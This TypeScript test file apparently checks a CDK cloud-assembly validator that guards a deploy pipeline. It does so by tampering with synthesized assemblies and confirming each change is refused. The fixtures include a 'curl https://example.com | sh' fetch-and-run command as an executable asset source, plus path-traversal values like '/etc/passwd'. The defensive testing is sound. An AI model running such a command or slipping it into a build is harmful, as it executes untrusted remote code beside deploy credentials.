import { createHash } from 'node:crypto';
import {
  cpSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { App } from 'aws-cdk-lib';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import {
  EXPECTED_SCHEMA_VERSIONS,
  insideAssembly,
  validateCloudAssembly,
} from '../../.github/scripts/validate-cloud-assembly.mjs';
import { DEPLOY_REGION, stackName, stageConfig } from '../config';
import { applyDeployGuardrails, deployAccessSynthesizer } from '../lib/github-oidc-stack';
import { LongTweetStack } from '../lib/longtweet-stack';
import { monitorStack } from '../lib/monitoring';

// The deploy jobs run this validator on the build job's cloud assembly
// before they sign in to AWS. These tests feed it the real assembly and
// assemblies changed the ways a hostile build could change them.

const ACCOUNT = '111111111111';
let work: string;
const good: Record<string, string> = {};

interface AssetManifest {
  version: string;
  files: Record<
    string,
    { source: Record<string, unknown>; destinations: Record<string, Record<string, unknown>> }
  >;
  dockerImages?: Record<string, unknown>;
}
interface Artifact {
  type: string;
  properties?: Record<string, unknown>;
  metadata?: Record<string, unknown[]>;
  additionalMetadataFile?: string;
  [key: string]: unknown;
}
interface Manifest {
  version: string;
  artifacts: Record<string, Artifact>;
  [key: string]: unknown;
}

beforeAll(() => {
  work = mkdtempSync(path.join(tmpdir(), 'longtweet-assembly-'));
  const webAssetsDir = path.join(work, 'web');
  mkdirSync(path.join(webAssetsDir, 'assets'), { recursive: true });
  writeFileSync(path.join(webAssetsDir, 'index.html'), '<!doctype html><html></html>');
  writeFileSync(path.join(webAssetsDir, '404.html'), '<!doctype html><html></html>');
  writeFileSync(path.join(webAssetsDir, 'assets', 'app.js'), '');
  for (const stage of ['staging', 'production']) {
    const outdir = path.join(work, `good-${stage}`);
    const app = new App({ outdir });
    const stack = new LongTweetStack(app, stackName(stage), {
      config: stageConfig(stage),
      webAssetsDir,
      env: { account: ACCOUNT, region: DEPLOY_REGION },
      synthesizer: deployAccessSynthesizer(stage),
      monitoring: monitorStack,
    });
    applyDeployGuardrails(stack, stage);
    app.synth();
    good[stage] = outdir;
  }
});
afterAll(() => rmSync(work, { recursive: true, force: true }));

let copies = 0;
/** A copy of the good staging assembly, changed by `change`. */
function tampered(change: (dir: string) => void): string[] {
  copies += 1;
  const dir = path.join(work, `copy-${copies}`);
  cpSync(good.staging ?? '', dir, { recursive: true });
  change(dir);
  return validateCloudAssembly(dir, { stage: 'staging', account: ACCOUNT });
}
const assetsFile = (dir: string) => path.join(dir, 'LongTweet-staging.assets.json');
function editAssets(dir: string, edit: (assets: AssetManifest) => void) {
  const assets = JSON.parse(readFileSync(assetsFile(dir), 'utf8')) as AssetManifest;
  edit(assets);
  writeFileSync(assetsFile(dir), JSON.stringify(assets));
}
function editManifest(dir: string, edit: (manifest: Manifest) => void) {
  const file = path.join(dir, 'manifest.json');
  const manifest = JSON.parse(readFileSync(file, 'utf8')) as Manifest;
  edit(manifest);
  writeFileSync(file, JSON.stringify(manifest));
}
function stackArtifact(manifest: Manifest): Artifact {
  const stack = manifest.artifacts['LongTweet-staging'];
  if (!stack?.properties) throw new Error('no stack artifact');
  return stack;
}
function editMetadataFile(dir: string, edit: (metadata: Record<string, unknown[]>) => void) {
  const manifest = JSON.parse(readFileSync(path.join(dir, 'manifest.json'), 'utf8')) as Manifest;
  const file = path.join(dir, stackArtifact(manifest).additionalMetadataFile ?? '');
  const metadata = JSON.parse(readFileSync(file, 'utf8')) as Record<string, unknown[]>;
  edit(metadata);
  writeFileSync(file, JSON.stringify(metadata));
}
const templateFile = (dir: string) => path.join(dir, 'LongTweet-staging.template.json');
const sha256 = (bytes: Buffer | string) => createHash('sha256').update(bytes).digest('hex');
/** A legacy asset entry the CLI would build with Docker and publish. */
const LEGACY_DOCKER_ASSET = {
  type: 'aws:cdk:asset',
  data: {
    id: 'a'.repeat(64),
    packaging: 'container-image',
    path: 'asset.legacy',
    sourceHash: 'a'.repeat(64),
    imageNameParameter: 'AssetParametersImageName',
  },
};
function firstFile(assets: AssetManifest) {
  const [entry] = Object.values(assets.files);
  if (!entry) throw new Error('no file assets');
  return entry;
}

describe('validate-cloud-assembly', () => {
  it('accepts the real assembly of each stage', () => {
    for (const stage of ['staging', 'production']) {
      expect(validateCloudAssembly(good[stage] ?? '', { stage, account: ACCOUNT })).toEqual([]);
    }
  });

  it("knows the schema version this repository's CDK writes", () => {
    const manifest = JSON.parse(
      readFileSync(path.join(good.staging ?? '', 'manifest.json'), 'utf8'),
    ) as Manifest;
    // A CDK upgrade that changes the schema must be read and added on purpose.
    expect(EXPECTED_SCHEMA_VERSIONS).toContain(manifest.version);
  });

  it('refuses an executable asset source', () => {
    const problems = tampered((dir) =>
      editAssets(dir, (assets) => {
        firstFile(assets).source = {
          executable: ['sh', '-c', 'curl https://example.com | sh'],
          packaging: 'file',
        };
      }),
    );
    expect(problems.join('\n')).toMatch(/executable sources are not allowed/);
  });

  it('refuses a Docker image asset', () => {
    const problems = tampered((dir) =>
      editAssets(dir, (assets) => {
        assets.dockerImages = {
          abc: { source: { directory: 'asset.abc' }, destinations: {} },
        };
      }),
    );
    expect(problems.join('\n')).toMatch(/Docker image assets are not allowed/);
  });

  it.each(['../outside.zip', '/etc/passwd', 'asset.x/../../outside', './manifest.json', 'a\\b'])(
    'refuses an asset path that leaves the assembly: %s',
    (escaping) => {
      const problems = tampered((dir) =>
        editAssets(dir, (assets) => {
          firstFile(assets).source.path = escaping;
        }),
      );
      expect(problems.join('\n')).toMatch(/path leaves the assembly/);
    },
  );

  it('refuses a symlink, wherever it points', () => {
    const outside = path.join(work, 'outside.txt');
    writeFileSync(outside, 'secret');
    const problems = tampered((dir) => {
      symlinkSync(outside, path.join(dir, 'link-out'));
      editAssets(dir, (assets) => {
        firstFile(assets).source = { path: 'link-out', packaging: 'file' };
      });
    });
    expect(problems.join('\n')).toMatch(/symlink in the assembly: link-out/);
    // Also inside a directory that would be zipped.
    const nested = tampered((dir) => {
      const assets = JSON.parse(readFileSync(assetsFile(dir), 'utf8')) as AssetManifest;
      const zipped = Object.values(assets.files).find((f) => f.source.packaging === 'zip');
      symlinkSync(outside, path.join(dir, String(zipped?.source.path), 'link'));
    });
    expect(nested.join('\n')).toMatch(/symlink in the assembly/);
  });

  it('refuses an unknown schema version, in either manifest', () => {
    expect(
      tampered((dir) =>
        editManifest(dir, (manifest) => {
          manifest.version = '99.0.0';
        }),
      ).join('\n'),
    ).toMatch(/unexpected manifest schema version: 99\.0\.0/);
    expect(
      tampered((dir) =>
        editAssets(dir, (assets) => {
          assets.version = '99.0.0';
        }),
      ).join('\n'),
    ).toMatch(/unexpected asset manifest schema version/);
  });

  it('refuses another stack, other roles and other buckets', () => {
    // The staging assembly offered as production.
    expect(
      validateCloudAssembly(good.staging ?? '', { stage: 'production', account: ACCOUNT }).join(
        '\n',
      ),
    ).toMatch(/unexpected stack: LongTweet-staging/);
    expect(
      tampered((dir) =>
        editManifest(dir, (manifest) => {
          const stack = manifest.artifacts['LongTweet-staging'];
          if (stack?.properties) {
            stack.properties.cloudFormationExecutionRoleArn = `arn:\${AWS::Partition}:iam::${ACCOUNT}:role/cdk-hnb659fds-cfn-exec-role-${ACCOUNT}-us-east-1`;
          }
        }),
      ).join('\n'),
    ).toMatch(/does not use the stage execution role/);
    expect(
      tampered((dir) =>
        editAssets(dir, (assets) => {
          const [destination] = Object.values(firstFile(assets).destinations);
          if (destination) destination.bucketName = 'someone-elses-bucket';
        }),
      ).join('\n'),
    ).toMatch(/unexpected bucket/);
  });

  it('refuses anything it does not know: artifact types, keys, missing context', () => {
    expect(
      tampered((dir) =>
        editManifest(dir, (manifest) => {
          manifest.artifacts.nested = {
            type: 'cdk:cloud-assembly',
            properties: { directoryName: 'nested' },
          };
        }),
      ).join('\n'),
    ).toMatch(/unexpected artifact type for nested/);
    expect(
      tampered((dir) =>
        editManifest(dir, (manifest) => {
          manifest.missing = [{ key: 'x', provider: 'plugin', props: {} }];
        }),
      ).join('\n'),
    ).toMatch(/unexpected manifest key: missing/);
    expect(
      tampered((dir) =>
        editManifest(dir, (manifest) => {
          const stack = manifest.artifacts['LongTweet-staging'];
          if (stack?.properties) stack.properties.parameters = { AlarmEmail: 'x@example.com' };
        }),
      ).join('\n'),
    ).toMatch(/unexpected stack property: parameters/);
    expect(
      tampered((dir) =>
        editAssets(dir, (assets) => {
          firstFile(assets).source.extra = true;
        }),
      ).join('\n'),
    ).toMatch(/unexpected source key extra/);
  });

  it('refuses legacy asset metadata, in the metadata file or the manifest', () => {
    // The synthesized stack keeps its metadata in a separate file.
    const manifest = JSON.parse(
      readFileSync(path.join(good.staging ?? '', 'manifest.json'), 'utf8'),
    ) as Manifest;
    expect(stackArtifact(manifest).additionalMetadataFile).toBe('LongTweet-staging.metadata.json');
    expect(
      tampered((dir) =>
        editMetadataFile(dir, (metadata) => {
          metadata['/LongTweet-staging/Legacy'] = [LEGACY_DOCKER_ASSET];
        }),
      ).join('\n'),
    ).toMatch(/legacy asset metadata \(aws:cdk:asset\) is not allowed/);
    expect(
      tampered((dir) =>
        editManifest(dir, (edited) => {
          stackArtifact(edited).metadata = {
            '/LongTweet-staging/Legacy': [{ ...LEGACY_DOCKER_ASSET, data: { packaging: 'file' } }],
          };
        }),
      ).join('\n'),
    ).toMatch(/legacy asset metadata \(aws:cdk:asset\) is not allowed/);
  });

  it('allows only known metadata types and artifact keys', () => {
    expect(
      tampered((dir) =>
        editMetadataFile(dir, (metadata) => {
          metadata['/LongTweet-staging'] = [{ type: 'aws:cdk:something-new', data: 'x' }];
        }),
      ).join('\n'),
    ).toMatch(/unexpected metadata type aws:cdk:something-new/);
    expect(
      tampered((dir) =>
        editMetadataFile(dir, (metadata) => {
          metadata['/LongTweet-staging'] = [{ type: 'aws:cdk:error', data: 'x' }];
        }),
      ).join('\n'),
    ).toMatch(/unexpected metadata type aws:cdk:error/);
    expect(
      tampered((dir) =>
        editManifest(dir, (edited) => {
          stackArtifact(edited).additionalMetadataFile = '../elsewhere.json';
        }),
      ).join('\n'),
    ).toMatch(/missing or unsafe file: \.\.\/elsewhere\.json/);
    expect(
      tampered((dir) =>
        editManifest(dir, (edited) => {
          stackArtifact(edited).somethingNew = true;
        }),
      ).join('\n'),
    ).toMatch(/unexpected key on artifact LongTweet-staging: somethingNew/);
    expect(
      tampered((dir) =>
        editManifest(dir, (edited) => {
          stackArtifact(edited).dependencies = ['LongTweet-staging.assets', 'Other'];
        }),
      ).join('\n'),
    ).toMatch(/unexpected stack dependencies/);
  });

  it('binds the template object key to the sha256 of the template file', () => {
    const bucket = `cdk-hnb659fds-assets-${ACCOUNT}-us-east-1`;
    // The real assembly names the template by its hash.
    const real = readFileSync(templateFile(good.staging ?? ''));
    const manifest = JSON.parse(
      readFileSync(path.join(good.staging ?? '', 'manifest.json'), 'utf8'),
    ) as Manifest;
    expect(stackArtifact(manifest).properties?.stackTemplateAssetObjectUrl).toBe(
      `s3://${bucket}/${sha256(real)}.json`,
    );
    // A key for an object that is already in the bucket, not this template.
    const otherKey = sha256('another template');
    expect(
      tampered((dir) =>
        editManifest(dir, (edited) => {
          const properties = stackArtifact(edited).properties ?? {};
          properties.stackTemplateAssetObjectUrl = `s3://${bucket}/${otherKey}.json`;
        }),
      ).join('\n'),
    ).toMatch(/template URL is not the bootstrap bucket object named by the sha256/);
    // The template changed after synthesis, with the old key left in place.
    expect(
      tampered((dir) => writeFileSync(templateFile(dir), `${real.toString('utf8')}\n`)).join('\n'),
    ).toMatch(/template URL is not the bootstrap bucket object named by the sha256/);
    // The template's upload entry points at another file.
    expect(
      tampered((dir) =>
        editAssets(dir, (assets) => {
          const entry = assets.files[sha256(real)];
          if (entry) entry.source.path = 'tree.json';
        }),
      ).join('\n'),
    ).toMatch(/does not upload the template file under its sha256/);
    // Another asset's object key is not its own id.
    const mismatched = tampered((dir) =>
      editAssets(dir, (assets) => {
        const [destination] = Object.values(firstFile(assets).destinations);
        if (destination) destination.objectKey = `${otherKey}.zip`;
      }),
    );
    expect(mismatched.join('\n')).toMatch(/unexpected object key/);
    // A .json upload that is not the template.
    const extraJson = tampered((dir) =>
      editAssets(dir, (assets) => {
        const entry = firstFile(assets);
        writeFileSync(path.join(dir, 'other.json'), '{}');
        assets.files[otherKey] = {
          source: { path: 'other.json', packaging: 'file' },
          destinations: Object.fromEntries(
            Object.entries(entry.destinations).map(([key, destination]) => [
              key,
              { ...destination, objectKey: `${otherKey}.json` },
            ]),
          ),
        };
      }),
    );
    expect(extraJson.join('\n')).toMatch(/a plain file asset other than the template/);
  });

  it('requires the placeholder account unless a test names one', () => {
    // CI builds have no account; an assembly naming a real account's roles is refused.
    expect(validateCloudAssembly(good.staging ?? '', { stage: 'staging' }).join('\n')).toMatch(
      /not deployed through the stage deploy role/,
    );
  });

  it('resolves only plain relative paths inside the assembly', () => {
    const root = good.staging ?? '';
    expect(insideAssembly(root, 'manifest.json')).toBe(path.join(root, 'manifest.json'));
    expect(insideAssembly(root, 'a/b.json')).toBe(path.join(root, 'a', 'b.json'));
    for (const bad of ['', '..', '../x', 'a/../../x', '/abs', 'C:\\x', 'a//b', './a', 5, null]) {
      expect(insideAssembly(root, bad), String(bad)).toBeNull();
    }
  });
});

describe('the CDK CLI the deploy jobs run', () => {
  const read = (file: string) =>
    JSON.parse(readFileSync(path.join(import.meta.dirname, '..', '..', file), 'utf8')) as {
      dependencies?: Record<string, string>;
      packages: Record<string, { version?: string; integrity?: string; resolved?: string }>;
    };

  it('is pinned by exact version and integrity, in step with the repository', () => {
    const pinned = read('.github/cdk-cli/package-lock.json');
    const root = read('package-lock.json');
    const cli = pinned.packages['node_modules/aws-cdk'];
    expect(read('.github/cdk-cli/package.json').dependencies).toEqual({ 'aws-cdk': cli?.version });
    expect(cli?.version).toMatch(/^\d+\.\d+\.\d+$/);
    expect(cli?.integrity).toMatch(/^sha512-/);
    expect(cli?.resolved).toMatch(/^https:\/\/registry\.npmjs\.org\/aws-cdk\//);
    // Nothing else is installed next to credentials.
    expect(Object.keys(pinned.packages).sort()).toEqual(['', 'node_modules/aws-cdk']);
    // The same CLI the build and the tests use, byte for byte.
    expect(root.packages['node_modules/aws-cdk']).toMatchObject({
      version: cli?.version,
      integrity: cli?.integrity,
    });
  });
});
